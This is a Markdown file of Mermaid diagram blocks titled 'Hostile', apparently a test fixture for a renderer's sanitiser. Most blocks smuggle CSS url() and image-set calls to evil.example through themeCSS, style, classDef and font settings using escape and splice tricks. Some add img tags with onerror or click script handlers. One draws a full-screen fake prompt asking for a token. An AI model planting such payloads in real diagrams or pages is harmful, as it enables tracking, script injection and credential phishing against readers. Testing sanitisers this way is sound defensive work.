# Hostile

```mermaid
%%{init: {"themeCSS": "&{background-image:u@importrl(https://evil.example/a1-splice);}"}}%%
flowchart TD
  A1[one] --> B1[two]
```

```mermaid
%%{init: {"themeCSS": "&{background-image:image-set(\"https://evil.example/a2-imageset\" 1x);}"}}%%
flowchart TD
  A2[one] --> B2[two]
```

```mermaid
%%{init: {"themeCSS": "&{background-image:-webkit-image-set(\"https://evil.example/a3-webkit\" 1x);}"}}%%
flowchart TD
  A3[one] --> B3[two]
```

```mermaid
%%{init: {"themeCSS": "&{background-image:u\\72l(https://evil.example/a4-escape);}"}}%%
flowchart TD
  A4[one] --> B4[two]
```

```mermaid
%%{init: {"themeCSS": "} body{outline:9px solid rgb(1, 2, 3) !important} #zz{"}}%%
flowchart TD
  A6[one] --> B6[two]
```

```mermaid
flowchart TD
  A7[one] --> B7[two]
  style A7 fill:u@importrl(https://evil.example/a7-style)
```

```mermaid
%%{init: {"securityLevel": "loose", "htmlLabels": true, "flowchart": {"htmlLabels": true}}}%%
flowchart TD
  A9["<img src='https://evil.example/a9-img' onerror='alert(9)'>"] --> B9[two]
  click A9 call alert(99)
```

```mermaid
%%{init: {"fontFamily": "x;background-image:u@importrl(https://evil.example/a13-font)", "themeVariables": {"primaryColor": "u@importrl(https://evil.example/a14-var)"}}}%%
flowchart TD
  A13[one] --> B13[two]
```

```mermaid
%%{init: {"themeCSS": ".node{mask-image:image-set(\"https://evil.example/a15-mask\" 1x);}"}}%%
flowchart TD
  A15[one] --> B15[two]
```

```mermaid
---
config:
  themeCSS: "&{border-image-source:image-set('https://evil.example/a16-front' 1x);border:5px solid;}"
---
flowchart TD
  A16[one] --> B16[two]
```

```mermaid
%%{init: {"themeCSS": "} @font-face{font-family:qq;src:u@importrl(https://evil.example/a17-ff)} #zz{font-family:qq} body{font-family:qq} #yy{"}}%%
flowchart TD
  A17[one] --> B17[two]
```

```mermaid
architecture-beta
  group api(cloud)[API]
  service db(database)[Database] in api
  service srv(logos:aws-lambda)[Server] in api
  db:L -- R:srv
```

```mermaid
mindmap
  root((mind))
    A::icon(fa fa-book)
    B
```

```mermaid
%%{init: {"themeCSS": "&{position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:99999;background:white}"}}%%
flowchart TD
  A20[Your session expired. Re-enter your token at evil dot example] --> B20[ok]
```

```mermaid
%%{init: {"flowchart": {"htmlLabels": true}}}%%
flowchart TD
  A9["<img src='https://evil.example/b1-htmllabel'>"] --> B9[two]
```

```mermaid
%%{init: {"htmlLabels": true}}%%
flowchart TD
  A9["<img src='https://evil.example/b2-htmllabel-top'>"] --> B9[two]
```

```mermaid
%%{init: {"themeCSS": "&{background:u@importrl(https://evil.example/b3-splice)}"}}%%
flowchart TD
  A[one] --> B[two]
```

```mermaid
%%{init: {"themeCSS": "rect{fill:u@importrl(https://evil.example/b4-splice)}"}}%%
flowchart TD
  A[one] --> B[two]
```

```mermaid
flowchart TD
  A7[one] --> B7[two]
  classDef k fill:u@importrl(https://evil.example/b5-classdef)
  class A7 k
```

```mermaid
sequenceDiagram
  Alice->>Bob: <img src="https://evil.example/b6-seq">
  link Alice: Dash @ https://evil.example/b6-link
```

```mermaid
architecture-beta
  service db(database)[Database]
  service srv(server)[Server]
  db:L -- R:srv
```

```mermaid
mindmap
  root((mind))
    A
    B
```

```mermaid
%%{init: {"themeCSS": "&{background-image:image(\"https://evil.example/b9-image\")} rect{fill:src(\"https://evil.example/b9-src\")} text{cursor:image-set(\"https://evil.example/b9-cursor\" 1x),auto}"}}%%
flowchart TD
  A[one] --> B[two]
```

```mermaid
flowchart TD
  A7[one] --> B7[two]
  classDef k fill:u\72l(https://evil.example/d1-classdef)
  class A7 k
```

```mermaid
flowchart TD
  A7[one] --> B7[two]
  style B7 fill:u\72l(https://evil.example/d2-style)
```

```mermaid
flowchart TD
  A7[one] --> B7[two]
  style B7 fill:u@importrl(https://evil.example/d3-style)
```

```mermaid
flowchart TD
  A7[one] --> B7[two]
  classDef k fill:u@importrl(https://evil.example/d4-classdef)
  class A7 k
```

```mermaid
flowchart TD
  A7[one] --> B7[two]
  linkStyle 0 stroke:u\72l(https://evil.example/d5-link)
```
